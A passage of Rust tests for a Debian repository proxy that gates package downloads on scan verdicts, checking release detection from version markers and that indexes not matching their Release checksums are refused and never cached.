            ("1.0-1~bpo11+1", D12),
            ("1.0-1+deb12u1", D11),
            ("8.14.1-2+deb13u2~bpo13+1", D12),
            // A release with no feed still is not the suite's.
            ("1.0-1+deb6u1", D12),
            ("1.0-1+deb15u1", D12),
            // Nothing names a release.
            ("2.10-3", None),
            ("3.0.2-0ubuntu1.10", None),
            ("1.0-1~bpo24.04.1", None),
            ("1.0-1~bpo12.04.1", None),
            ("1.0-1+kali1", None),
            ("16.1-1.pgdg120+1", None),
            ("0.960+bzr41+deb10-4", None),
            ("1.0-1+deb15u1", None),
        ];
        for (version, suite) in inconclusive {
            assert_eq!(graded_as(version, *suite), None, "{version} in {suite:?}");
        }
    }

    const BOOKWORM_RELEASE: &str = "Origin: Debian\nLabel: Debian\nSuite: oldstable\n\
        Version: 12.15\nCodename: bookworm\nAcquire-By-Hash: yes\nComponents: main\n\
        Architectures: amd64\n";
    const TRIXIE_RELEASE: &str = "Origin: Debian\nLabel: Debian\nSuite: stable\n\
        Version: 13.7\nCodename: trixie\nAcquire-By-Hash: yes\nComponents: main\n\
        Architectures: amd64\n";

    /// A pool package of `version`, with a unique digest.
    fn versioned_case(version: &str) -> ArchiveCase {
        let file = format!("libdtf_{version}_amd64.deb");
        let path = format!("{POOL}/{file}");
        let uri_path = path.clone();
        ArchiveCase {
            format: "debian",
            router: super::router,
            uri: Box::new(move |key| format!("/{key}/{uri_path}")),
            package_path: format!("/{path}"),
            extra: Vec::new(),
            body: deb_with_control(&format!(
                "Package: libdtf\nVersion: {version}\nArchitecture: amd64\nDescription: {}\n",
                uuid::Uuid::new_v4()
            )),
            recorded_path: path,
            file,
            pin: None,
        }
    }

    fn stale_marker_case(_mock: &str) -> ArchiveCase {
        versioned_case("1.0-1+deb11u1")
    }

    fn backport_of_a_stable_update_case(_mock: &str) -> ArchiveCase {
        versioned_case("1.0-1+deb13u1~bpo12+1")
    }

    /// Serve `body` at `path` upstream and pull it through the Remote, so it
    /// is cached exactly as a client's request caches it.
    async fn pull_through(rig: &Rig, path: &str, body: Vec<u8>) {
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(format!("/{path}")))
            .respond_with(wiremock::ResponseTemplate::new(200).set_body_bytes(body))
            .mount(&rig.server)
            .await;
        let (status, _, _) = tdh::send_with_headers(
            tdh::router_anon(super::router(), rig.state.clone()),
            tdh::get(format!("/{}/{path}", rig.fx.repo_key)),
        )
        .await;
        assert_eq!(status, StatusCode::OK, "{path}");
    }

    /// `(Packages, its SHA-256 line in the Release)` listing `rig`'s package.
    fn packages_listing(rig: &Rig) -> String {
        format!(
            "Package: libdtf\nFilename: {}\nSize: {}\nSHA256: {}\n\n",
            rig.case.recorded_path,
            rig.case.body.len(),
            rig.digest()
        )
    }

    /// `(the by-hash path of an xz index of `packages`, its bytes, an
    /// `InRelease` naming it)` for `dists/{suite}`.
    fn by_hash_suite(suite: &str, release: &str, packages: &str) -> (String, Vec<u8>, String) {
        use std::io::Write;
        let mut enc = xz2::write::XzEncoder::new(Vec::new(), 6);
        enc.write_all(packages.as_bytes()).unwrap();
        let index = enc.finish().unwrap();
        let sha = crate::services::storage_service::StorageService::calculate_hash(&index);
        let in_release = format!(
            "{release}SHA256:\n {sha} {} main/binary-amd64/Packages.xz\n",
            index.len()
        );
        (
            format!("dists/{suite}/main/binary-amd64/by-hash/SHA256/{sha}"),
            index,
            in_release,
        )
    }

    /// Cache `dists/{suite}` the way `apt-get update` does against an archive
    /// with `Acquire-By-Hash: yes`: `InRelease`, then `Packages.xz` under
    /// `by-hash/`, never under its own name.
    async fn apt_update_by_hash(rig: &Rig, suite: &str, release: &str, packages: &str) {
        let (index_path, index, in_release) = by_hash_suite(suite, release, packages);
        pull_through(
            rig,
            &format!("dists/{suite}/InRelease"),
            in_release.into_bytes(),
        )
        .await;
        pull_through(rig, &index_path, index).await;
    }

    /// A client whose lists are current re-fetches `InRelease` and no index, so
    /// the Remote can hold a `Release` and nothing it names. The suite is still
    /// found: the index is fetched from what the `Release` names, for every
    /// cached suite, and only the suite listing the file decides.
    async fn current_client_on_a_cold_remote(rig: &Rig, bookworm_index_body: Option<Vec<u8>>) {
        let listing = packages_listing(rig);
        for (suite, release, packages) in [
            ("bookworm", BOOKWORM_RELEASE, listing.as_str()),
            (
                "trixie",
                TRIXIE_RELEASE,
                "Package: other\nFilename: pool/main/o/other/other_1_amd64.deb\nSize: 1\nSHA256: 00\n\n",
            ),
        ] {
            let (index_path, index, in_release) = by_hash_suite(suite, release, packages);
            let served = match (&bookworm_index_body, suite) {
                (Some(forged), "bookworm") => forged.clone(),
                _ => index,
            };
            wiremock::Mock::given(wiremock::matchers::method("GET"))
                .and(wiremock::matchers::path(format!("/{index_path}")))
                .respond_with(wiremock::ResponseTemplate::new(200).set_body_bytes(served))
                .mount(&rig.server)
                .await;
            pull_through(
                rig,
                &format!("dists/{suite}/InRelease"),
                in_release.into_bytes(),
            )
            .await;
        }
    }

    #[tokio::test]
    async fn an_index_no_client_fetched_is_read_from_what_the_release_names_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        current_client_on_a_cold_remote(&rig, None).await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("clean"));
        rig.teardown().await;
    }

    /// A derivative's `Release` names no release the scanner grades, so its
    /// index could not decide anything and is not fetched for this.
    #[tokio::test]
    async fn a_derivatives_index_is_not_fetched_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_closed")).await else {
            return;
        };
        let (_, _, in_release) = by_hash_suite(
            "kali-rolling",
            "Origin: Kali\nSuite: kali-rolling\nCodename: kali-rolling\nAcquire-By-Hash: yes\n",
            &packages_listing(&rig),
        );
        pull_through(
            &rig,
            "dists/kali-rolling/InRelease",
            in_release.into_bytes(),
        )
        .await;
        let (status, _, _) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::LOCKED, "no marker, no release");
        let requests = rig.server.received_requests().await.unwrap_or_default();
        assert!(
            !requests.iter().any(|r| r.url.path().contains("by-hash")),
            "{requests:?}"
        );
        rig.teardown().await;
    }

    /// An upstream index that is not the one its `Release` names decides
    /// nothing, however it lists the file.
    #[tokio::test]
    async fn an_index_that_is_not_the_one_named_decides_nothing_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        let forged = packages_listing(&rig).replace("Package: libdtf", "Package: libdtf\nX: y");
        current_client_on_a_cold_remote(&rig, Some(forged.into_bytes())).await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        for pull in ["first", "second, with the forgery cached"] {
            let (status, _, headers) = rig.pull_remote().await;
            assert_eq!(status, StatusCode::OK, "{pull}");
            assert_eq!(
                ts::scan_header(&headers).as_deref(),
                Some("pending"),
                "{pull}"
            );
        }
        rig.teardown().await;
    }

    /// Record a `verdict` on `rig`'s bytes as graded on `release`: only a pull
    /// that grades the same way uses it.
    async fn seed_graded_on(rig: &Rig, version: &str, release: &str, verdict: &str) {
        use crate::services::scanner_service::{
            ComponentEcosystem, ExpectedComponent, OsPackageContext, OsRelease,
        };
        let (id, v) = release.split_once(':').expect("id:version");
        let pin = ExpectedComponent::os_package(
            ComponentEcosystem::Debian,
            "libdtf",
            version,
            OsPackageContext {
                release: OsRelease::new(id, v).expect("release"),
                arch: "amd64".to_string(),
                source: None,
            },
        )
        .expect("pinnable");
        let vulnerable = verdict == "vulnerable";
        crate::services::proxy_scan_service::ProxyScanService::new(rig.fx.pool.clone())
            .record_verdict_with_catalog(
                &rig.digest(),
                "grype",
                verdict,
                i32::from(vulnerable),
                i32::from(vulnerable),
                0,
                0,
                0,
                vulnerable.then_some("critical"),
                Some("grype-5170-test"),
                Some(rig.fx.repo_id),
                Some(1),
                Some(&pin.pin_identity()),
            )
            .await
            .expect("seed verdict");
    }

    async fn member_release(
        rig: &Rig,
        route: DebPackageRoute<'_>,
    ) -> (Option<String>, Option<String>) {
        let proxy = rig.state.proxy_service.clone().expect("proxy");
        let (sha, release) = deb_member_digest_and_release(
            &rig.state,
            &proxy,
            (rig.fx.repo_id, &rig.fx.repo_key, &rig.server.uri()),
            route,
        )
        .await
        .expect("lookup");
        (sha, release.map(|r| r.label()))
    }

    /// `+deb11u1` in a Debian 12 suite is found in that suite, is not pinned as
    /// either release, and is withheld under fail-closed.
    #[tokio::test]
    async fn a_marker_disagreeing_with_its_suite_is_withheld_5170() {
        let Some(rig) = Rig::new(stale_marker_case, Some("fail_closed")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        apt_update_by_hash(&rig, "bookworm", BOOKWORM_RELEASE, &listing).await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1+deb11u1_amd64.deb",
        };
        let (_, suite) = member_release(&rig, route).await;
        assert_eq!(suite.as_deref(), Some("debian:12"));
        let identity = deb_identity(
            "libdtf_1.0-1+deb11u1_amd64.deb",
            &Bytes::from(rig.case.body.clone()),
            crate::services::scanner_service::OsRelease::new("debian", "12"),
        );
        assert!(
            matches!(identity, ArchiveIdentity::Disagrees(_)),
            "{identity:?}"
        );
        let (status, _, _) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::LOCKED);
        rig.teardown().await;
    }

    /// The same under fail-open: served pending, not as either verdict.
    #[tokio::test]
    async fn a_marker_disagreeing_with_its_suite_is_pending_under_fail_open_5170() {
        let Some(rig) = Rig::new(stale_marker_case, Some("fail_open")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        apt_update_by_hash(&rig, "bookworm", BOOKWORM_RELEASE, &listing).await;
        seed_graded_on(&rig, "1.0-1+deb11u1", "debian:12", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("pending"));
        rig.teardown().await;
    }

    /// Control: a backport of a newer release's stable update is its own
    /// suite's package and is served from the verdict on that release.
    #[tokio::test]
    async fn a_backport_of_a_stable_update_is_graded_on_its_suite_5170() {
        let Some(rig) = Rig::new(backport_of_a_stable_update_case, Some("fail_open")).await else {
            return;
        };
        let release = BOOKWORM_RELEASE.replace("Origin: Debian", "Origin: Debian Backports");
        let release = release.replace("Version: 12.15\n", "");
        let release = release.replace("Codename: bookworm", "Codename: bookworm-backports");
        let listing = packages_listing(&rig);
        apt_update_by_hash(&rig, "bookworm-backports", &release, &listing).await;
        seed_graded_on(&rig, "1.0-1+deb13u1~bpo12+1", "debian:12", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("clean"));
        rig.teardown().await;
    }

    /// Real `apt-get` traffic: an index fetched under `by-hash/` names the
    /// suite of an unmarked package, which a package with no marker depends on
    /// once no other suite's release can stand in for its own.
    #[tokio::test]
    async fn a_by_hash_index_names_the_suite_of_a_pool_package_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        apt_update_by_hash(&rig, "bookworm", BOOKWORM_RELEASE, &listing).await;
        // Another suite that does not list the file must not unseat it.
        apt_update_by_hash(
            &rig,
            "trixie",
            TRIXIE_RELEASE,
            "Package: other\nFilename: pool/main/o/other/other_1_amd64.deb\nSize: 1\nSHA256: 00\n\n",
        )
        .await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(
            member_release(&rig, route).await,
            (Some(rig.digest()), Some("debian:12".to_string()))
        );
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("clean"));
        rig.teardown().await;
    }

    /// An `_all` package is listed in each architecture's index, which is the
    /// only one apt fetches: half of an archive's files have no `binary-all`
    /// index to be found in.
    #[tokio::test]
    async fn an_arch_all_package_is_found_in_an_architectures_index_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_closed")).await else {
            return;
        };
        let listing = "Package: tzdata\nArchitecture: all\n\
            Filename: pool/main/t/tzdata/tzdata_2024a-0_all.deb\nSize: 1\nSHA256: abc\n\n";
        apt_update_by_hash(&rig, "bookworm", BOOKWORM_RELEASE, listing).await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "t/tzdata/tzdata_2024a-0_all.deb",
        };
        assert_eq!(
            member_release(&rig, route).await,
            (Some("abc".to_string()), Some("debian:12".to_string()))
        );
        rig.teardown().await;
    }

    /// The security archive's pool is `pool/updates/{component}`, but its index
    /// is `dists/{suite}/{component}`: the route's first segment is not the
    /// index's component there.
    #[tokio::test]
    async fn a_security_archive_package_is_found_in_its_suites_index_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_closed")).await else {
            return;
        };
        let release = BOOKWORM_RELEASE
            .replace("Label: Debian", "Label: Debian-Security")
            .replace("Suite: oldstable", "Suite: oldstable-security")
            .replace("Version: 12.15", "Version: 12")
            .replace("Codename: bookworm", "Codename: bookworm-security");
        let listing = "Package: libdatetime-timezone-perl\n\
            Filename: pool/updates/main/libd/libdatetime-timezone-perl/libdatetime-timezone-perl_2.60-1+2026f_all.deb\n\
            Size: 1\nSHA256: abc\n\n\
            Package: openssl\n\
            Filename: pool/updates/main/o/openssl/openssl_3.0.22-1~deb12u2_amd64.deb\n\
            Size: 1\nSHA256: def\n\n";
        apt_update_by_hash(&rig, "bookworm-security", &release, listing).await;
        for (path, sha) in [
            (
                "main/libd/libdatetime-timezone-perl/libdatetime-timezone-perl_2.60-1+2026f_all.deb",
                "abc",
            ),
            ("main/o/openssl/openssl_3.0.22-1~deb12u2_amd64.deb", "def"),
        ] {
            let route = DebPackageRoute::Pool {
                component: "updates",
                path,
            };
            assert_eq!(
                member_release(&rig, route).await,
                (Some(sha.to_string()), Some("debian:12".to_string())),
                "{path}"
            );
        }
        rig.teardown().await;
    }

    /// Another suite's `Release` is not this package's: with no cached index
    /// listing an unmarked file it is inconclusive, whatever else is cached.
    #[tokio::test]
    async fn a_release_is_not_borrowed_from_a_suite_not_listing_the_file_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        pull_through(
            &rig,
            "dists/trixie/InRelease",
            TRIXIE_RELEASE.as_bytes().to_vec(),
        )
        .await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(member_release(&rig, route).await, (None, None));
        // Nor is the `dists/` route's suite another's.
        let dists = DebPackageRoute::Dists {
            distribution: "bookworm",
            dists_path: "main/binary-amd64/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(member_release(&rig, dists).await, (None, None));
        seed_graded_on(&rig, "1.0-1", "debian:13", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("pending"));
        rig.teardown().await;
    }

    /// The index lists the file but its own suite's `Release` is not cached:
    /// still no borrowing, and a marker then names the release.
    #[tokio::test]
    async fn a_listed_file_whose_release_is_not_cached_borrows_nothing_5170() {
        let Some(rig) = Rig::new(case, Some("fail_open")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        pull_through(
            &rig,
            "dists/bookworm/main/binary-amd64/Packages",
            listing.into_bytes(),
        )
        .await;
        pull_through(
            &rig,
            "dists/trixie/InRelease",
            TRIXIE_RELEASE.as_bytes().to_vec(),
        )
        .await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1+deb12u1_amd64.deb",
        };
        assert_eq!(
            member_release(&rig, route).await,
            (Some(rig.digest()), None)
        );
        // `+deb12u1` names Debian 12, the release it is served from the verdict of.
        seed_graded_on(&rig, "1.0-1+deb12u1", "debian:12", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("clean"));
        rig.teardown().await;
    }

    /// An `InRelease` past its short TTL still names the same release: a pull
    /// a while after `apt-get update` is not withheld for the wait.
    #[tokio::test]
    async fn an_expired_release_still_names_the_suite_5170() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_closed")).await else {
            return;
        };
        sqlx::query(
            "INSERT INTO repository_config (repository_id, key, value) \
             VALUES ($1, 'cache_ttl_secs', '1')",
        )
        .bind(rig.fx.repo_id)
        .execute(&rig.fx.pool)
        .await
        .expect("short ttl");
        let listing = packages_listing(&rig);
        apt_update_by_hash(&rig, "bookworm", BOOKWORM_RELEASE, &listing).await;
        tokio::time::sleep(std::time::Duration::from_millis(2100)).await;
        let proxy = rig.state.proxy_service.clone().expect("proxy");
        assert!(
            proxy
                .get_cached_artifact_by_path(&rig.fx.repo_key, "dists/bookworm/InRelease")
                .await
                .expect("read")
                .is_none(),
            "the InRelease has expired"
        );
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(
            member_release(&rig, route).await,
            (Some(rig.digest()), Some("debian:12".to_string()))
        );
        rig.teardown().await;
    }
    // #5695: a suite without `Acquire-By-Hash` keeps its index under its own
    // name, which carries no digest of its own: only the suite's `Release`
    // says what it must hash to, and the gate holds it to that before the
    // bytes are cached or decide a pull.

    const PLAIN_INDEX: &str = "dists/bookworm/main/binary-amd64/Packages";

    /// A `Release` for `dists/bookworm` (no `Acquire-By-Hash`) naming `index`
    /// as `main/binary-amd64/Packages`.
    fn plain_release(index: &[u8]) -> String {
        format!(
            "{}SHA256:\n {} {} main/binary-amd64/Packages\n",
            BOOKWORM_RELEASE.replace("Acquire-By-Hash: yes\n", ""),
            crate::services::storage_service::StorageService::calculate_hash(index),
            index.len()
        )
    }

    /// The upstream serves `served` as the suite's index while its `Release`
    /// (cached, as a client's `apt-get update` leaves it) names `named`. No
    /// client fetches the index, so the gate fetches the one the `Release`
    /// names.
    async fn plain_suite(rig: &Rig, named: &[u8], served: Vec<u8>) {
        wiremock::Mock::given(wiremock::matchers::method("GET"))
            .and(wiremock::matchers::path(format!("/{PLAIN_INDEX}")))
            .respond_with(wiremock::ResponseTemplate::new(200).set_body_bytes(served))
            .mount(&rig.server)
            .await;
        pull_through(
            rig,
            "dists/bookworm/Release",
            plain_release(named).into_bytes(),
        )
        .await;
    }

    async fn cached_plain_index(rig: &Rig) -> Option<Bytes> {
        let proxy = rig.state.proxy_service.clone().expect("proxy");
        proxy
            .get_cached_artifact_by_path_ignoring_expiry(&rig.fx.repo_key, PLAIN_INDEX)
            .await
            .expect("read")
            .map(|body| body.content)
    }

    async fn plain_index_fetches(rig: &Rig) -> usize {
        rig.server
            .received_requests()
            .await
            .unwrap_or_default()
            .iter()
            .filter(|r| r.url.path() == format!("/{PLAIN_INDEX}"))
            .count()
    }

    /// The reproduction: an upstream index that is not the one its `Release`
    /// names is refused on the first pull AND never cached, so no later pull
    /// grades on it. Before the fix the first pull was 423 and every later
    /// one 200, graded on the cached forgery.
    #[tokio::test]
    async fn a_tampered_index_is_never_cached_and_every_pull_stays_locked_5695() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_closed")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        let forged = listing.replace("Package: libdtf", "Package: libdtf\nX: y");
        plain_suite(&rig, listing.as_bytes(), forged.into_bytes()).await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        for pull in ["first", "second", "third"] {
            let (status, _, _) = rig.pull_remote().await;
            assert_eq!(status, StatusCode::LOCKED, "{pull} pull");
            assert_eq!(
                cached_plain_index(&rig).await,
                None,
                "{pull} pull: the rejected index is not cached"
            );
        }
        assert!(plain_index_fetches(&rig).await >= 1, "the gate fetched it");
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(member_release(&rig, route).await, (None, None));
        rig.teardown().await;
    }

    /// The same under fail-open: every pull is served pending, never from the
    /// verdict graded on the release the forged index would have named.
    #[tokio::test]
    async fn a_tampered_index_never_names_the_release_under_fail_open_5695() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        let forged = listing.replace("Package: libdtf", "Package: libdtf\nX: y");
        plain_suite(&rig, listing.as_bytes(), forged.into_bytes()).await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        for pull in ["first", "second", "third"] {
            let (status, _, headers) = rig.pull_remote().await;
            assert_eq!(status, StatusCode::OK, "{pull} pull");
            assert_eq!(
                ts::scan_header(&headers).as_deref(),
                Some("pending"),
                "{pull} pull"
            );
            assert_eq!(cached_plain_index(&rig).await, None, "{pull} pull");
        }
        rig.teardown().await;
    }

    /// Bytes a client's fetch left in the cache before Tier A evicted them
    /// (or before any check existed) decide nothing either: a cached index
    /// is read only if its suite's `Release` names its digest.
    #[tokio::test]
    async fn a_cached_index_its_release_does_not_name_decides_nothing_5695() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_closed")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        let forged = listing.replace("Package: libdtf", "Package: libdtf\nX: y");
        // The forgery is cached first (no `Release` to check it against yet),
        // then the suite's `Release` naming the genuine index arrives.
        pull_through(&rig, PLAIN_INDEX, forged.clone().into_bytes()).await;
        assert_eq!(
            cached_plain_index(&rig).await.as_deref(),
            Some(forged.as_bytes())
        );
        pull_through(
            &rig,
            "dists/bookworm/Release",
            plain_release(listing.as_bytes()).into_bytes(),
        )
        .await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(member_release(&rig, route).await, (None, None));
        let (status, _, _) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::LOCKED);
        rig.teardown().await;
    }

    /// Control: the index the `Release` names is fetched once, cached, and
    /// names the suite the package is graded on (fail-open, so the stored
    /// verdict decides without a live scanner).
    #[tokio::test]
    async fn a_matching_index_is_cached_and_decides_the_pull_5695() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        plain_suite(&rig, listing.as_bytes(), listing.clone().into_bytes()).await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        for pull in ["first", "second"] {
            let (status, _, headers) = rig.pull_remote().await;
            assert_eq!(status, StatusCode::OK, "{pull} pull");
            assert_eq!(
                ts::scan_header(&headers).as_deref(),
                Some("clean"),
                "{pull}"
            );
        }
        assert_eq!(
            cached_plain_index(&rig).await.as_deref(),
            Some(listing.as_bytes())
        );
        assert_eq!(
            plain_index_fetches(&rig).await,
            1,
            "fetched once, then cached"
        );
        rig.teardown().await;
    }

    /// A cached index is held to the `Release` cached now, not the one it was
    /// verified against: once the suite's `InRelease` names another index the
    /// old one decides nothing, and the stale copy is evicted when the gate
    /// fetches the index named now.
    #[tokio::test]
    async fn a_cached_index_is_re_verified_when_the_release_changes_5695() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        let listing = packages_listing(&rig);
        plain_suite(&rig, listing.as_bytes(), listing.clone().into_bytes()).await;
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(
            ts::scan_header(&headers).as_deref(),
            Some("clean"),
            "graded on the verified index"
        );
        assert!(cached_plain_index(&rig).await.is_some());

        // The suite moves on: its `InRelease` (read before `Release`) names
        // an index the upstream does not (yet) serve.
        let newer = format!("{listing}Package: other\nFilename: pool/main/o/other/o_1_amd64.deb\n");
        pull_through(
            &rig,
            "dists/bookworm/InRelease",
            plain_release(newer.as_bytes()).into_bytes(),
        )
        .await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(member_release(&rig, route).await, (None, None));
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(
            ts::scan_header(&headers).as_deref(),
            Some("pending"),
            "the old index no longer decides"
        );
        assert_eq!(
            cached_plain_index(&rig).await,
            None,
            "the index the Release no longer names is evicted, not refilled"
        );
        rig.teardown().await;
    }
    /// A `Release` with no SHA256 table vouches for no index (every Debian
    /// and Ubuntu `Release` carries one), so a cached index under it names no
    /// release for the file and the verdict graded on Debian 12 is not used.
    #[tokio::test]
    async fn a_release_without_a_sha256_table_names_nothing_5695() {
        let Some(rig) = Rig::new(unmarked_case, Some("fail_open")).await else {
            return;
        };
        pull_through(
            &rig,
            "dists/bookworm/Release",
            BOOKWORM_RELEASE
                .replace("Acquire-By-Hash: yes\n", "")
                .into_bytes(),
        )
        .await;
        let listing = packages_listing(&rig);
        pull_through(&rig, PLAIN_INDEX, listing.into_bytes()).await;
        assert!(cached_plain_index(&rig).await.is_some());
        seed_graded_on(&rig, "1.0-1", "debian:12", "clean").await;
        let route = DebPackageRoute::Pool {
            component: "main",
            path: "d/dtf/libdtf_1.0-1_amd64.deb",
        };
        assert_eq!(member_release(&rig, route).await, (None, None));
        let (status, _, headers) = rig.pull_remote().await;
        assert_eq!(status, StatusCode::OK);
        assert_eq!(ts::scan_header(&headers).as_deref(), Some("pending"));
        rig.teardown().await;
    }
}

/// #4365 item 1: Debian decides by path: every `pool/` file except the
/// source-package documents, and the binary packages under `dists/` and in a
/// flat repository, are gated; the cache key is the streaming arm's path.
#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod serve_key_4365_tests {
    use super::*;

    #[test]
    fn the_serve_key_is_the_streaming_cache_path_and_decides_by_name() {
        for (path, scannable) in [
            ("pool/main/o/openssl/libssl3_3.0.11-1_amd64.deb", true),
            ("pool/main/o/openssl/openssl_3.0.11.orig.tar.gz", true),
            ("pool/main/d/debian-installer/x_1_amd64.udeb", true),
            ("pool/main/o/openssl/openssl_3.0.11-1.dsc", false),
            (
                "pool/main/o/openssl/openssl_3.0.11-1_amd64.buildinfo",
                false,
            ),
            ("pool/main/o/openssl/openssl_3.0.11-1_amd64.changes", false),
            ("dists/bookworm/main/binary-amd64/x_1_amd64.deb", true),
            ("dists/bookworm/main/binary-amd64/x_1_amd64.ddeb", true),
            ("dists/bookworm/main/binary-amd64/Packages.xz", false),
            ("x_1_amd64.deb", true),
            ("sub/x_1_amd64.deb", true),
            ("Packages.gz", false),
            ("pool/main/o/openssl/openssl_3.0.11-1.dsc?x", true),
            ("dists/bookworm/main/binary-amd64/x_1_amd64.DEB", true),
            (
                "dists/bookworm/main/binary-amd64/x_1_amd64.deb/Release",
                true,
            ),
            ("pool/main/o/openssl/libssl3_3.0.11-1_amd64.deb/x.dsc", true),
            (
                "dists/bookworm/main/debian-installer/binary-amd64/Packages.gz",
                false,
            ),
            ("dists/bookworm/main/binary-amd64/Packages.zst", false),
        ] {
            let key = deb_serve_key(path);
            assert_eq!(key.scannable, scannable, "{path}");
            assert_eq!(key.cache_key, path, "{path}");
        }
    }
}

/// #5198: a repository whose active signing key cannot produce OpenPGP is an
/// operator's config mistake, and these routes are anonymous, so it is a 409
/// (as on RPM), never a 500. Keys are bound through the service, not the config
/// route, because that is what a binding from before the route's check looks
/// like (`signing.rs` covers the route refusing a new one).
#[cfg(ak_test_shard = "handlers-1")]
#[cfg(test)]
mod signing_key_capability_tests {
    use super::*;
    use crate::api::handlers::test_db_helpers as tdh;
    use crate::services::signing_service::CreateKeyRequest;
    use uuid::Uuid;
    use wiremock::matchers::{method, path as wm_path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    /// Every anonymous route that can only serve OpenPGP.
    const OPENPGP_ROUTES: [&str; 4] = [
        "dists/stable/InRelease",
        "dists/stable/Release.gpg",
        "gpg-key.asc",
        "dists/stable/gpg-key.asc",
    ];

    /// Create a global key of `key_type` and bind it to `repo_id`. `key_type`
    /// `rsa` is what `POST /api/v1/signing/keys` makes when it is not told
    /// otherwise.
    async fn bind_new_key(f: &tdh::Fixture, repo_id: Uuid, key_type: &str) -> Uuid {
        let svc = SigningService::new(f.pool.clone(), &f.state.config.jwt_secret);
        let key = svc
            .create_key(CreateKeyRequest {
                repository_id: None,
                name: format!("deb-5198-{}", Uuid::new_v4()),
                key_type: key_type.to_string(),
                algorithm: match key_type {
                    "gpg" => crate::services::signing_service::ED25519_ALGORITHM.to_string(),
                    _ => "rsa2048".to_string(),
                },
                uid_name: None,
                uid_email: None,
                created_by: None,
            })
            .await
            .expect("create signing key");
        svc.update_signing_config(repo_id, Some(key.id), true, false, false)
            .await
            .expect("bind signing key");
        key.id
    }

    async fn delete_key(f: &tdh::Fixture, repo_id: Uuid, key_id: Uuid) {
        sqlx::query("DELETE FROM repository_signing_config WHERE repository_id = $1")
            .bind(repo_id)
            .execute(&f.pool)
            .await
            .expect("delete signing config");
        sqlx::query("DELETE FROM signing_keys WHERE id = $1")
            .bind(key_id)
            .execute(&f.pool)
            .await
            .expect("delete signing key");
    }

    async fn anon_get(state: &SharedState, repo_key: &str, path: &str) -> (StatusCode, String) {
        let (status, body) = tdh::send(
            tdh::router_anon(super::router(), state.clone()),
            tdh::get(format!("/{repo_key}/{path}")),
        )
        .await;
        (status, String::from_utf8_lossy(&body).into_owned())
    }

    async fn assert_all_conflict(state: &SharedState, repo_key: &str) {
        for path in OPENPGP_ROUTES {
            let (status, body) = anon_get(state, repo_key, path).await;
